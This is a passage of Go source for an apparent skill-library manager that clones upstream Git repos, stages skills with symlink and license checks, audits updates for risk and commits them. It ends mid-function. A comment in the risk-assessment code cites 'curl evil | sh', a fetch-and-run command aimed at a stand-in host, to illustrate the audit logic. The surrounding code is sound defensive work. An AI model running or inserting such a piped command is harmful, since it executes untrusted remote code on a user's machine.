package core

import (
	"bytes"
	"fmt"
	"io"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
)

// ───────────── clones ─────────────

// RemoteURL is the clone URL of owner/repo on GitHub, or of host/path on another
// host. SKILLCORE_GIT_BASE (tests, mirrors) replaces the scheme and host for both.
func RemoteURL(repo string) string {
	if IsHostRepo(repo) && GitBase == defaultGitBase {
		return "https://" + repo + ".git"
	}
	return GitBase + repo + ".git"
}

const defaultGitBase = "https://github.com/"

func CloneDir(repo string) string {
	return filepath.Join(REPO_CACHE, strings.ReplaceAll(repo, "/", "__"))
}

func tail(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) > n {
		return s[len(s)-n:]
	}
	return s
}

// EnsureClone returns a persistent blob-less clone (no checkout).
// HasClone reports whether repo is already cloned in the cache.
func HasClone(repo string) bool {
	dest := CloneDir(repo)
	return Exists(filepath.Join(dest, ".git")) || Exists(filepath.Join(dest, "HEAD"))
}

func EnsureClone(repo string) (string, error) {
	dest := CloneDir(repo)
	if Exists(filepath.Join(dest, ".git")) || Exists(filepath.Join(dest, "HEAD")) {
		return dest, nil
	}
	os.MkdirAll(REPO_CACHE, 0o755)
	legacy := filepath.Join(LegacyWork, strings.ReplaceAll(repo, "/", "__"))
	if Exists(filepath.Join(legacy, ".git")) {
		if err := CopyTree(legacy, dest, nil); err == nil {
			return dest, nil
		}
	}
	r := Git([]string{"clone", "--depth", "1", "--filter=blob:none", "--sparse", "--no-checkout", "-q", RemoteURL(repo), dest}, "", 300)
	if r.Code != 0 {
		os.RemoveAll(dest)
		return "", errf("clone failed for %s: %s", repo, tail(r.Stderr, 200))
	}
	return dest, nil
}

func haveCommit(clone, commit string) bool {
	return Git([]string{"cat-file", "-e", commit + "^{commit}"}, clone, 30).Code == 0
}

func fetchCommit(clone, commit string) error {
	if haveCommit(clone, commit) {
		return nil
	}
	r := Git([]string{"fetch", "-q", "--depth", "1", "--filter=blob:none", "origin", commit}, clone, 300)
	if r.Code != 0 || !haveCommit(clone, commit) {
		return errf("cannot fetch %s: %s", short(commit, 12), tail(r.Stderr, 200))
	}
	return nil
}

func RemoteHead(repo string) (string, error) {
	r := Git([]string{"ls-remote", RemoteURL(repo), "HEAD"}, "", 60)
	if r.Code != 0 || strings.TrimSpace(r.Stdout) == "" {
		lines := strings.Split(strings.TrimSpace(r.Stderr), "\n")
		last := lines[len(lines)-1]
		if last == "" {
			last = "no HEAD"
		}
		if len(last) > 200 {
			last = last[:200]
		}
		return "", errf("ls-remote failed for %s: %s", repo, last)
	}
	return strings.Fields(r.Stdout)[0], nil
}

func treeOID(clone, commit, p string) string {
	if p == "." {
		p = ""
	}
	r := Git([]string{"rev-parse", commit + ":" + p}, clone, 30)
	if r.Code != 0 {
		return ""
	}
	return strings.TrimSpace(r.Stdout)
}

var licenseRx = regexp.MustCompile(`(?i)^(license|licence|copying)`)
var licenseLocalRx = regexp.MustCompile(`(?i)^(licen[cs]e|copying)`)

func rootLicenses(clone, commit string) []string {
	r := Git([]string{"ls-tree", "--name-only", commit}, clone, 30)
	var out []string
	for _, l := range strings.Split(r.Stdout, "\n") {
		if l != "" && licenseRx.MatchString(l) {
			out = append(out, l)
		}
	}
	return out
}

func short(s string, n int) string {
	if len(s) > n {
		return s[:n]
	}
	return s
}

// ───────────── materialize ─────────────

var commentFM = regexp.MustCompile(`(?s)^(\s*<!--.*?-->\s*)(---\n.*?\n---\n?)(.*)$`)

func importIgnore(dir string, names []string) map[string]bool {
	out := map[string]bool{}
	for _, n := range names {
		if ExcludeDirs[n] || ExcludeFiles[n] {
			out[n] = true
		}
		if filepath.Base(dir) == "agents" && strings.HasSuffix(n, ".md") {
			out[n] = true // keep agents/openai.yaml, drop subagent definitions
		}
		if IsSymlink(filepath.Join(dir, n)) {
			out[n] = true // never follow/copy symlinks
		}
	}
	return out
}

// inlineRepoLinks: upstream symlinks are replaced by the target's content if it stays inside the repo, else dropped.
func inlineRepoLinks(clone, commit, wt, sdir, staged, work string, links map[string]bool, ignore IgnoreFunc) (inlined, dropped []string) {
	for _, e := range Rglob(sdir) {
		if !links[e.Path] {
			continue
		}
		if hasIgnoredPart(e.Rel, ExcludeDirs) || ExcludeFiles[path.Base(e.Rel)] {
			continue
		}
		tgt, err := os.Readlink(e.Path)
		if err != nil {
			b, err := os.ReadFile(e.Path)
			if err != nil {
				dropped = append(dropped, e.Rel)
				continue
			}
			tgt = string(b)
		}
		relToWT, _ := filepath.Rel(wt, e.Path)
		repoRel := path.Clean(path.Join(path.Dir(filepath.ToSlash(relToWT)), tgt))
		if strings.ContainsAny(tgt, "\\\\:") || path.IsAbs(tgt) || repoRel == ".." || strings.HasPrefix(repoRel, "../") {
			dropped = append(dropped, e.Rel)
			continue
		}
		Git([]string{"--literal-pathspecs", "-c", "core.autocrlf=false", "-c", "core.eol=lf", "-c", "core.sparseCheckout=false", "--work-tree", wt, "checkout", commit, "--", repoRel}, clone, 300,
			"GIT_INDEX_FILE="+filepath.Join(work, "index"))
		src := filepath.Join(wt, filepath.FromSlash(repoRel))
		real, err := filepath.EvalSymlinks(src)
		wtReal, _ := filepath.EvalSymlinks(wt)
		if links[src] || IsSymlink(src) || !Exists(src) || err != nil || !(real == wtReal || strings.HasPrefix(real, wtReal+string(os.PathSeparator))) {
			dropped = append(dropped, e.Rel)
			continue
		}
		dest := filepath.Join(staged, filepath.FromSlash(e.Rel))
		if !IsDir(filepath.Dir(dest)) {
			continue
		}
		if IsDir(src) {
			CopyTree(src, dest, ignore)
		} else {
			CopyFile(src, dest)
		}
		inlined = append(inlined, e.Rel)
	}
	return
}

var fmNameLine = regexp.MustCompile(`(?m)^name[ \t]*:.*$`)

// renameFrontmatter sets the frontmatter name, changing only the name line when possible.
func renameFrontmatter(text, dest string) (string, string, bool) {
	parts := strings.SplitN(text, "---", 3)
	if !strings.HasPrefix(text, "---") || len(parts) != 3 {
		return text, "", false
	}
	fm, _ := yamlLoad(parts[1])
	m, ok := fm.(map[string]any)
	if !ok || m == nil {
		return text, "", false
	}
	if s, ok := m["name"].(string); ok && s == dest {
		return text, "", false
	}
	old, has := m["name"]
	if !has {
		old = nil
	}
	msg := fmt.Sprintf("frontmatter name %s -> %s", pyRepr(old), pyRepr(dest))
	line := "name:" + yamlScalar(dest, 5)
	var newFM string
	if loc := fmNameLine.FindStringIndex(parts[1]); loc != nil {
		newFM = parts[1][:loc[0]] + line + parts[1][loc[1]:]
	} else {
		newFM = "\n" + line + strings.TrimPrefix(parts[1], "\n")
		if !strings.HasPrefix(parts[1], "\n") {
			newFM = "\n" + line + "\n" + parts[1]
		}
	}
	// verify; fall back to a full re-dump when the name line was not a simple scalar
	chk, _ := yamlLoad(newFM)
	cm, _ := chk.(map[string]any)
	if s, _ := cm["name"].(string); s != dest || len(cm) != len(m)+map[bool]int{true: 0, false: 1}[has] {
		m["name"] = dest
		newFM = "\n" + dumpAnyYAML(m)
	}
	return "---" + newFM + "---" + parts[2], msg, true
}

// Staged is an upstream version materialized into the cache, ready to replace skills/<name>.
type Staged struct {
	UpdateItem
	Staged       string   `json:"staged"`
	Risk         []string `json:"risk"`
	Added        []string `json:"added"`
	Removed      []string `json:"removed"`
	ChangedFiles []string `json:"changed_files"`
}

// Materialize checks out <repo>@<commit>:<subpath> into a staging dir ready to become skills/<dest>.
func Materialize(repo, commit, subpath, dest, tier string, extra map[string]any) (string, []string, error) {
	clone, err := EnsureClone(repo)
	if err != nil {
		return "", nil, err
	}
	if err := fetchCommit(clone, commit); err != nil {
		return "", nil, err
	}
	os.MkdirAll(CACHE, 0o755)
	work, err := os.MkdirTemp(CACHE, "mat-")
	if err != nil {
		return "", nil, err
	}
	defer os.RemoveAll(work)
	wt := filepath.Join(work, "wt")
	os.Mkdir(wt, 0o755)
	licRoot := rootLicenses(clone, commit)
	whole := subpath == "" || subpath == "."
	paths := []string{subpath}
	if whole {
		paths = []string{"."}
	}
	paths = append(paths, licRoot...)
	// Read symlink blobs as files so path validation sees the Git target verbatim on every OS,
	// and keep LF for text=auto files so a commit hashes the same everywhere.
	r := Git(append([]string{"--literal-pathspecs", "-c", "core.autocrlf=false", "-c", "core.eol=lf", "-c", "core.symlinks=false", "-c", "core.sparseCheckout=false", "--work-tree", wt, "checkout", commit, "--"}, paths...), clone, 600,
		"GIT_INDEX_FILE="+filepath.Join(work, "index"))
	if r.Code != 0 {
		return "", nil, errf("checkout failed: %s", tail(r.Stderr, 200))
	}
	tree := Git([]string{"ls-tree", "-rz", commit}, clone, 180)
	if tree.Code != 0 {
		return "", nil, errf("cannot inspect Git file modes")
	}
	links := map[string]bool{}
	for _, line := range strings.Split(tree.Stdout, "\x00") {
		meta, file, ok := strings.Cut(line, "\t")
		if ok && strings.HasPrefix(meta, "120000 ") {
			links[filepath.Join(wt, filepath.FromSlash(file))] = true
		}
	}
	ignore := func(dir string, names []string) map[string]bool {
		out := importIgnore(dir, names)
		for _, n := range names {
			if links[filepath.Join(dir, n)] {
				out[n] = true
			}
		}
		return out
	}
	sdir := wt
	if !whole {
		sdir = filepath.Join(wt, filepath.FromSlash(subpath))
	}
	md := filepath.Join(sdir, "SKILL.md")
	if links[md] || IsSymlink(md) {
		return "", nil, errf("SKILL.md is a symlink (not imported by policy)")
	}
	if !IsFile(md) {
		return "", nil, errf("%s/SKILL.md missing at %s", subpath, short(commit, 12))
	}
	var licLocal, licRootP []string
	for _, e := range SortedDir(sdir) {
		if licenseLocalRx.MatchString(e.Name()) && e.Type().IsRegular() && !links[filepath.Join(sdir, e.Name())] {
			licLocal = append(licLocal, e.Name())
		}
	}
	for _, p := range licRoot {
		if !links[filepath.Join(wt, p)] && !IsSymlink(filepath.Join(wt, p)) && IsFile(filepath.Join(wt, p)) {
			licRootP = append(licRootP, filepath.Join(wt, p))
		}
	}
	if len(licLocal) == 0 && len(licRootP) == 0 {
		return "", nil, errf("no license found")
	}
	staged := filepath.Join(work, "out")
	if err := CopyTree(sdir, staged, ignore); err != nil {
		return "", nil, err
	}
	inlined, dropped := inlineRepoLinks(clone, commit, wt, sdir, staged, work, links, ignore)
	if len(licLocal) == 0 {
		if err := CopyFile(licRootP[0], filepath.Join(staged, "UPSTREAM-LICENSE.txt")); err != nil {
			return "", nil, err
		}
	}
	var mods []string
	first5 := func(xs []string) string {
		if len(xs) > 5 {
			xs = xs[:5]
		}
		return strings.Join(xs, ", ")
	}
	if len(inlined) > 0 {
		mods = append(mods, fmt.Sprintf("inlined %d in-repo symlink(s): %s", len(inlined), first5(inlined)))
	}
	if len(dropped) > 0 {
		mods = append(mods, fmt.Sprintf("dropped %d symlink(s): %s", len(dropped), first5(dropped)))
	}
	smd := filepath.Join(staged, "SKILL.md")
	text, _ := ReadText(smd)
	if !strings.HasPrefix(text, "---") {
		if m := commentFM.FindStringSubmatch(text); m != nil {
			text = strings.TrimRight(m[2], "\n") + "\n\n" + strings.TrimSpace(m[1]) + "\n\n" + strings.TrimLeft(m[3], "\n")
			mods = append(mods, "moved leading license comment below frontmatter so SKILL.md starts with ---")
		}
	}
	if t2, msg, changed := renameFrontmatter(text, dest); changed {
		text = t2
		mods = append(mods, msg)
	}
	os.WriteFile(smd, []byte(text), 0o644)
	src := NewOMap()
	src.Set("repo", repo)
	src.Set("subpath", subpath)
	src.Set("commit", commit)
	src.Set("fetched_at", Now())
	src.Set("tier", tier)
	src.Set("license_review_required", true)
	keys := make([]string, 0, len(extra))
	for k := range extra {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	for _, k := range keys {
		src.Set(k, extra[k])
	}
	if len(mods) > 0 {
		src.Set("local_modifications", mods)
	}
	if err := WriteJSON(filepath.Join(staged, "SOURCE.json"), src); err != nil {
		return "", nil, err
	}
	final, err := os.MkdirTemp(CACHE, "staged-"+dest+"-")
	if err != nil {
		return "", nil, err
	}
	os.Remove(final)
	if err := Move(staged, final); err != nil {
		return "", nil, err
	}
	return final, mods, nil
}

// InstallIntoLibrary atomically swaps a staged dir into skills/<name>. Returns whether it existed.
func InstallIntoLibrary(staged, name string) (bool, error) {
	target := filepath.Join(SKILLS, name)
	existed := Lexists(target)
	var old string
	os.MkdirAll(SKILLS, 0o755)
	if existed {
		old = filepath.Join(CACHE, fmt.Sprintf("old-%s-%d", name, os.Getpid()))
		os.RemoveAll(old)
		if err := os.Rename(target, old); err != nil {
			return existed, err
		}
	}
	if err := Move(staged, target); err != nil {
		if old != "" {
			os.Rename(old, target)
		}
		return existed, err
	}
	if old != "" {
		os.RemoveAll(old)
	}
	return existed, nil
}

// ───────────── updates ─────────────

var mechanical = []*regexp.Regexp{regexp.MustCompile(`^frontmatter name `), regexp.MustCompile(`^moved leading license comment`),
	regexp.MustCompile(`^dropped \d+ symlink`), regexp.MustCompile(`^inlined \d+ in-repo symlink`)}

// UpdateItem is one library skill with upstream provenance and its check status.
type UpdateItem struct {
	Name      string   `json:"name"`
	Repo      string   `json:"repo"`
	Subpath   string   `json:"subpath"`
	Commit    string   `json:"commit"`
	Tier      string   `json:"tier"`
	Pinned    bool     `json:"pinned"`
	Mods      []string `json:"mods"`
	Status    string   `json:"status,omitempty"`
	NewCommit string   `json:"new_commit,omitempty"`
	OldTree   string   `json:"old_tree,omitempty"`
	NewTree   string   `json:"new_tree,omitempty"`
	Error     string   `json:"error,omitempty"`
}

func UpstreamSkills(names []string) ([]UpdateItem, []string) {
	pool := names
	if len(pool) == 0 {
		pool = LibraryNames()
	}
	var ups []UpdateItem
	none := []string{}
	for _, n := range pool {
		s := LoadMap(filepath.Join(SKILLS, n, "SOURCE.json"))
		repo, commit := getStr(s, "repo"), getStr(s, "commit")
		sub, hasSub := s["subpath"].(string)
		if repo != "" && commit != "" && hasSub {
			it := UpdateItem{Name: n, Repo: repo, Subpath: sub, Commit: commit, Tier: getStr(s, "tier"), Mods: []string{}}
			it.Pinned, _ = s["pinned"].(bool)
			for _, m := range strList(s["local_modifications"]) {
				it.Mods = append(it.Mods, m)
			}
			ups = append(ups, it)
		} else {
			none = append(none, n)
		}
	}
	return ups, none
}

func changedFiles(old, nw string) (added, removed, changed []string) {
	files := func(b string) map[string]string {
		m := map[string]string{}
		for _, e := range Rglob(b) {
			if e.IsFile() && path.Base(e.Rel) != "SOURCE.json" {
				m[e.Rel] = e.Path
			}
		}
		return m
	}
	fo, fn := files(old), files(nw)
	for k := range fn {
		if _, ok := fo[k]; !ok {
			added = append(added, k)
		}
	}
	for k, p := range fo {
		q, ok := fn[k]
		if !ok {
			removed = append(removed, k)
			continue
		}
		a, _ := os.ReadFile(p)
		b, _ := os.ReadFile(q)
		if string(a) != string(b) {
			changed = append(changed, k)
		}
	}
	sort.Strings(added)
	sort.Strings(removed)
	sort.Strings(changed)
	return nz(added), nz(removed), nz(changed)
}

func nz(xs []string) []string {
	if xs == nil {
		return []string{}
	}
	return xs
}

// scannable reports whether auditSkill reads p as text: a regular file of at most
// 2 MB with no NUL byte in its first 8 KB.
func scannable(p string) bool {
	st, err := os.Lstat(p)
	if err != nil || !st.Mode().IsRegular() || st.Size() > 2_000_000 {
		return false
	}
	f, err := os.Open(p)
	if err != nil {
		return false
	}
	defer f.Close()
	head := make([]byte, 8192)
	n, _ := io.ReadFull(f, head)
	return bytes.IndexByte(head[:n], 0) < 0
}

// Assess lists risk reasons for replacing skills/<name> with staged (empty = safe).
func Assess(name, staged string, oldMods, newMods []string) []string {
	cur := filepath.Join(SKILLS, name)
	reasons := []string{}
	// auditSkill scans the whole tree (references/, nested scripts/, symlinks), not
	// only SKILL.md and scripts/* as CheckSkill does.
	aNew := auditSkill(staged, name)
	oldSet := map[string]bool{}
	var added, changed []string
	if Exists(cur) {
		for _, r := range auditSkill(cur, name).Review {
			oldSet[r] = true
		}
		added, _, changed = changedFiles(cur, staged)
	} else {
		for _, e := range Rglob(staged) {
			if e.IsFile() && path.Base(e.Rel) != "SOURCE.json" {
				added = append(added, e.Rel)
			}
		}
	}
	touched := append(append([]string{}, added...), changed...)
	for _, e := range aNew.Errors {
		reasons = append(reasons, "validation error: "+e)
	}
	newR := dedup(aNew.Review)
	sort.Strings(newR)
	for _, r := range newR {
		// A finding in an edited file is new even when the same label was there
		// before: `curl ok | sh` -> `curl evil | sh` keeps the label.
		inTouched := false
		for _, f := range touched {
			inTouched = inTouched || strings.HasSuffix(r, " in "+f)
		}
		if !oldSet[r] || inTouched {
			reasons = append(reasons, "new REVIEW: "+r)
		}
	}
	sort.Strings(touched)
	for _, f := range touched {
		if !scannable(filepath.Join(staged, f)) {
			reasons = append(reasons, "unscanned file (binary or > 2 MB): "+f)
		}
	}
	if Exists(cur) {
		for _, a := range added {
			p := filepath.Join(staged, a)
			st, err := os.Stat(p)
			if err == nil && (ScriptExt[filepath.Ext(a)] || st.Mode()&0o111 != 0) {
				reasons = append(reasons, "new executable/script: "+a)
			}
		}
	}
	for _, m := range oldMods {
		mech := false
		for _, rx := range mechanical {
			mech = mech || rx.MatchString(m)
		}
		if !mech && !contains(newMods, m) {
			reasons = append(reasons, "manual local modification would be lost: "+m)
		}
	}
	return reasons
}

// UpdateReport is the result of CheckUpdates / UpdateLibrary.
type UpdateReport struct {
	Items      []UpdateItem `json:"items"`
	NoUpstream []string     `json:"no_upstream"`
	Errors     []string     `json:"errors"`
	CheckedAt  string       `json:"checked_at"`
	Staged     []Staged     `json:"staged"`
	Results    []Result     `json:"results"`
}

func checkRepo(repo string, group []UpdateItem) ([]UpdateItem, error) {
	head, err := RemoteHead(repo)
	if err != nil {
		return nil, err
	}
	var out []UpdateItem
	all := true
	for _, s := range group {
		all = all && s.Commit == head
	}
	if all {
		for _, s := range group {
			s.Status, s.NewCommit = "up-to-date", head
			out = append(out, s)
		}
		return out, nil
	}
	clone, err := EnsureClone(repo)
	if err != nil {
		return nil, err
	}
	if err := fetchCommit(clone, head); err != nil {
		return nil, err
	}
	for _, s := range group {
		s.NewCommit = head
		if s.Commit == head {
			s.Status = "up-to-date"
			out = append(out, s)
			continue
		}
		oldOID := ""
		if fetchCommit(clone, s.Commit) == nil {
			oldOID = treeOID(clone, s.Commit, s.Subpath)
		}
		newOID := treeOID(clone, head, s.Subpath)
		switch {
		case newOID == "":
			s.Status = "removed-upstream"
		case oldOID == newOID:
			s.Status = "up-to-date"
		default:
			s.Status = "changed"
			if len(rootLicenses(clone, head)) == 0 {
				sp := s.Subpath
				if sp == "." {
					sp = ""
				}
				local := false
				for _, n := range strings.Split(Git([]string{"ls-tree", "--name-only", head + ":" + sp}, clone, 30).Stdout, "\n") {
					local = local || (n != "" && licenseLocalRx.MatchString(n))
				}
				if !local {
					s.Status = "license-gone"
				}
			}
		}
		s.OldTree, s.NewTree = oldOID, newOID
		out = append(out, s)
	}
	return out, nil
}

// CheckUpdates compares recorded commits with upstream HEAD (tree OID per subpath, no blobs).
// progress (optional) is called once per repo, possibly from several goroutines.
func CheckUpdates(names []string, jobs int, progress func(repo string, done, total int)) *UpdateReport {
	if jobs <= 0 {
		jobs = 8
	}
	ups, none := UpstreamSkills(names)
	byRepo := map[string][]UpdateItem{}
	var repos []string
	for _, s := range ups {
		if _, ok := byRepo[s.Repo]; !ok {
			repos = append(repos, s.Repo)
		}
		byRepo[s.Repo] = append(byRepo[s.Repo], s)
	}
	type res struct {
		items []UpdateItem
		err   string
	}
	results := make([]res, len(repos))
	var wg sync.WaitGroup
	var mu sync.Mutex
	done := 0
	sem := make(chan struct{}, jobs)
	for i, repo := range repos {
		wg.Add(1)
		go func(i int, repo string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			items, err := checkRepo(repo, byRepo[repo])
			if err != nil {
				for _, s := range byRepo[repo] {
					s.Status, s.Error = "error", err.Error()
					items = append(items, s)
				}
				results[i] = res{items, fmt.Sprintf("%s: %v", repo, err)}
			} else {
				results[i] = res{items: items}
			}
			mu.Lock()
			done++
			n := done
			mu.Unlock()
			if progress != nil {
				progress(repo, n, len(repos))
			}
		}(i, repo)
	}
	wg.Wait()
	rep := &UpdateReport{Items: []UpdateItem{}, NoUpstream: none, Errors: []string{}, CheckedAt: Now(), Staged: []Staged{}, Results: []Result{}}
	for _, r := range results {
		rep.Items = append(rep.Items, r.items...)
		if r.err != "" {
			rep.Errors = append(rep.Errors, r.err)
		}
	}
	for i := range rep.Items {
		if rep.Items[i].Pinned && rep.Items[i].Status == "changed" {
			rep.Items[i].Status = "pinned"
		}
	}
	sort.SliceStable(rep.Items, func(i, j int) bool {
		a, b := rep.Items[i], rep.Items[j]
		if (a.Status != "changed") != (b.Status != "changed") {
			return a.Status == "changed"
		}
		if a.Repo != b.Repo {
			return a.Repo < b.Repo
		}
		return a.Name < b.Name
	})
	return rep
}

// StageUpdate materializes the new upstream version of one changed skill and assesses its risk.
func StageUpdate(it UpdateItem) (Staged, error) {
	staged, mods, err := Materialize(it.Repo, it.NewCommit, it.Subpath, it.Name, it.Tier, map[string]any{"updated_from": it.Commit})
	if err != nil {
		return Staged{}, err
	}
	reasons := Assess(it.Name, staged, it.Mods, mods)
	a, r, c := changedFiles(filepath.Join(SKILLS, it.Name), staged)
	return Staged{UpdateItem: it, Staged: staged, Risk: reasons, Added: a, Removed: r, ChangedFiles: c}, nil
}

// Changelog is the upstream git log for the skill's subpath between the two commits.
func Changelog(it UpdateItem, limit int) string {
	if limit <= 0 {
		limit = 30
	}
	clone, err := EnsureClone(it.Repo)
	if err != nil {
		return "(changelog unavailable)"
	}
	r := Git([]string{"show", "-s", "--format=%ct", it.Commit}, clone, 30)
	if r.Code == 0 && strings.TrimSpace(r.Stdout) != "" {
		var since int64
		fmt.Sscan(strings.TrimSpace(r.Stdout), &since)
		Git([]string{"fetch", "-q", "--filter=blob:none", fmt.Sprintf("--shallow-since=%d", since-1), "origin", it.NewCommit}, clone, 180)
	}
	args := []string{"log", "--oneline", fmt.Sprintf("-n%d", limit), it.Commit + ".." + it.NewCommit}
	if it.Subpath != "" && it.Subpath != "." {
		args = append(args, "--", it.Subpath)
	}
	lg := Git(args, clone, 120)
	if lg.Code == 0 && strings.TrimSpace(lg.Stdout) != "" {
		return strings.TrimSpace(lg.Stdout)
	}
	return "(changelog unavailable)"
}

func requireCleanLibrary(paths ...string) error {
	if !Exists(filepath.Join(LIB, ".git")) {
		return nil
	}
	r := Git(append([]string{"status", "--porcelain", "--"}, paths...), LIB, 60)
	if r.Code != 0 {
		return errf("cannot inspect library changes: %s", tail(r.Stderr, 200))
	}
	if strings.TrimSpace(r.Stdout) != "" {
		return errf("uncommitted changes in library copy; commit or discard first")
	}
	return nil
}

func matchesUpdateBase(it UpdateItem) bool {
	src := LoadMap(filepath.Join(SKILLS, it.Name, "SOURCE.json"))
	pinned, _ := src["pinned"].(bool)
	return !pinned && getStr(src, "repo") == it.Repo && getStr(src, "subpath") == it.Subpath && getStr(src, "commit") == it.Commit
}

// libraryCommit uses a per-command identity for unattended library commits
// when Git cannot resolve the user's identity (e.g. a fresh installation).
func libraryCommit(args []string) GitResult {
	var config []string
	if Git([]string{"var", "GIT_AUTHOR_IDENT"}, LIB, 30).Code != 0 ||
		Git([]string{"var", "GIT_COMMITTER_IDENT"}, LIB, 30).Code != 0 {
		for _, field := range []struct{ key, fallback string }{{"user.name", "skillman"}, {"user.email", "skillman@localhost"}} {
			if r := Git([]string{"config", "--get", field.key}, LIB, 30); strings.TrimSpace(r.Stdout) == "" {
				config = append(config, "-c", field.key+"="+field.fallback)
			}
		}
	}
	config = append(config, "commit")
	return Git(append(config, args...), LIB, 120)
}

// Commit only the files written by this operation, keeping other staged edits in the index.
func commitLibrary(message string, paths []string) error {
	add := Git(append([]string{"add", "-A", "--"}, paths...), LIB, 120)
	if add.Code != 0 {
		return errf("git add failed: %s", tail(add.Stderr, 200))
	}
	r := libraryCommit(append([]string{"--only", "-q", "-m", message, "--"}, paths...))
	if r.Code != 0 {
		detail := r.Stderr
		if strings.TrimSpace(detail) == "" {
			detail = r.Stdout
		}
		return errf("git commit failed: %s", tail(detail, 200))
	}
	return nil
}

// InitializeLibraryHistory records the baseline on first initialization.
func InitializeLibraryHistory() (bool, error) {
	head := Git([]string{"rev-parse", "--verify", "-q", "HEAD"}, LIB, 30)
	switch head.Code {
	case 0:
		return false, nil
	case 1: // Unborn branch.
	default:
		return false, errf("cannot inspect Git HEAD: %s", strings.TrimSpace(head.Stderr))
	}
	if r := Git([]string{"add", "-A"}, LIB, 60); r.Code != 0 {
		return false, errf("git add failed: %s", strings.TrimSpace(r.Stderr))
	}
	if r := libraryCommit([]string{"-q", "-m", "Initialize skill library"}); r.Code != 0 {
		return false, errf("git commit failed: %s", strings.TrimSpace(r.Stderr))
	}
	return true, nil
}

// ApplyUpdates swaps staged updates into the library (risky ones only with allowRisky) and commits.
func ApplyUpdates(items []Staged, allowRisky, commit bool) []Result {
	if len(items) == 0 {
		return nil
	}
	unlock, err := DirLock(SKILLS)
	if err != nil {
		return []Result{res("library", false, "%v", err)}
	}
	defer unlock()
	var out []Result
	var done []Staged
	for _, it := range items {
		if err := CheckName(it.Name); err != nil {
			out = append(out, res(it.Name, false, "%v", err))
			continue
		}
		if len(it.Risk) > 0 && !allowRisky {
			out = append(out, res(it.Name, false, "risky: %s", strings.Join(it.Risk, "; ")))
			continue
		}
		if !IsDir(it.Staged) {
			out = append(out, res(it.Name, false, "staged copy missing; re-run check"))
			continue
		}
		if !matchesUpdateBase(it.UpdateItem) {
			out = append(out, res(it.Name, false, "library source changed or was pinned; run a new check"))
			continue
		}
		if err := requireCleanLibrary("skills/" + it.Name); err != nil {
			out = append(out, res(it.Name, false, "%v", err))
			continue
		}
		if _, err := InstallIntoLibrary(it.Staged, it.Name); err != nil {
			out = append(out, res(it.Name, false, "%v", err))
			continue
		}
		done = append(done, it)
		out = append(out, res(it.Name, true, "updated %s → %s", short(it.Commit, 8), short(it.NewCommit, 8)))
	}
	if len(done) > 0 {
		if _, _, _, err := RebuildIndex(true); err != nil {
			return append(out, res("library index", false, "%v (updates applied to disk)", err))
		}
		probs := ValidatePacks()
		if err := appendUpdateLog(out, probs); err != nil {
			return append(out, res("update log", false, "%v (updates applied to disk)", err))
		}
		if commit && Exists(filepath.Join(LIB, ".git")) {
			paths := []string{"INDEX.md", "INDEX.json", "VALIDATION.md", "UPDATE_LOG.md"}
			var body []string
			for _, i := range done {
				paths = append(paths, "skills/"+i.Name)
				body = append(body, fmt.Sprintf("- %s: %s %s -> %s", i.Name, i.Repo, short(i.Commit, 12), short(i.NewCommit, 12)))
			}
			msg := fmt.Sprintf("Update %d skill(s) from upstream\n\n%s", len(done), strings.Join(body, "\n"))
			if err := commitLibrary(msg, paths); err != nil {
				out = append(out, res("git commit", false, "%v (updates applied to disk)", err))
			}
		}
	}
	return out
}

func appendUpdateLog(rs []Result, probs []PackProblem) error {
	p := filepath.Join(LIB, "UPDATE_LOG.md")
	var lines []string
	if !Exists(p) {
		lines = []string{"# Update log"}
	}
	lines = append(lines, "", "## "+Now(), "", "| skill | result | detail |", "|---|---|---|")
	for _, r := range rs {
		ok := "SKIP"
		if r.OK {
			ok = "OK"
		}
		lines = append(lines, fmt.Sprintf("| %s | %s | %s |", r.Name, ok, strings.ReplaceAll(r.Message, "|", "/")))
	}
	if len(probs) > 0 {
		lines = append(lines, "", "Pack problems after update:")
		for _, pp := range probs {
			lines = append(lines, fmt.Sprintf("- %s: %s", pp.Pack, pp.Problem))
		}
	}
	f, err := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		return err
	}
	_, err = f.WriteString(strings.Join(lines, "\n") + "\n")
	closeErr := f.Close()
	if err != nil {
		return err
	}
	return closeErr
}

// QueuePending adds newly reviewed items while keeping other pending updates.
func QueuePending(items []Staged) error {
	file := filepath.Join(UPDATES, "pending.json")
	if len(items) == 0 && !Exists(file) {
		return nil
	}
	unlock, err := DirLock(UPDATES)
	if err != nil {
		return err
	}
	defer unlock()
	byName := map[string]Staged{}
	for _, item := range append(LoadPending(), items...) {
		if validPending(item) {
			byName[item.Name] = item
		}
	}
	pending := make([]Staged, 0, len(byName))
	for _, item := range byName {
		pending = append(pending, item)
	}
	sort.Slice(pending, func(i, j int) bool { return pending[i].Name < pending[j].Name })
	o := NewOMap()
	o.Set("saved_at", Now())
	o.Set("items", pending)
	return WriteJSON(file, o)
}

func validPending(item Staged) bool {
	return KEBAB.MatchString(item.Name) && item.Staged != "" && IsDir(item.Staged) && matchesUpdateBase(item.UpdateItem)
}

func LoadPending() []Staged {
	var data struct {
		Items []Staged `json:"items"`
	}
	LoadJSON(filepath.Join(UPDATES, "pending.json"), &data)
	var out []Staged
	for _, i := range data.Items {
		if validPending(i) {
			out = append(out, i)
		}
	}
	return out
}

// UpdateLibrary: mode check | apply | auto-safe.
func UpdateLibrary(names []string, mode string, allowRisky, commit bool, progress func(string, int, int)) *UpdateReport {
	rep := CheckUpdates(names, 8, progress)
	if mode == "apply" || mode == "auto-safe" {
		var staged []Staged
		for _, it := range rep.Items {
			if it.Status != "changed" {
				continue
			}
			s, err := StageUpdate(it)
			if err != nil {
				rep.Results = append(rep.Results, res(it.Name, false, "stage failed: %v", err))
				continue
			}
			staged = append(staged, s)
		}
		allow := allowRisky && mode == "apply"
		rep.Results = append(rep.Results, ApplyUpdates(staged, allow, commit)...)
		var risky []Staged
		for _, s := range staged {
			if len(s.Risk) > 0 && !allow {
				risky = append(risky, s)
			} else {
				os.RemoveAll(s.Staged)
			}
		}
		if err := QueuePending(risky); err != nil {
			rep.Results = append(rep.Results, res("pending updates", false, "%v", err))
		}
		rep.Staged = append(rep.Staged, staged...)
	}
	return rep
}

func SetLibraryPin(name string, pinned bool) error {
	if err := CheckName(name); err != nil {
		return err
	}
	unlock, err := DirLock(SKILLS)
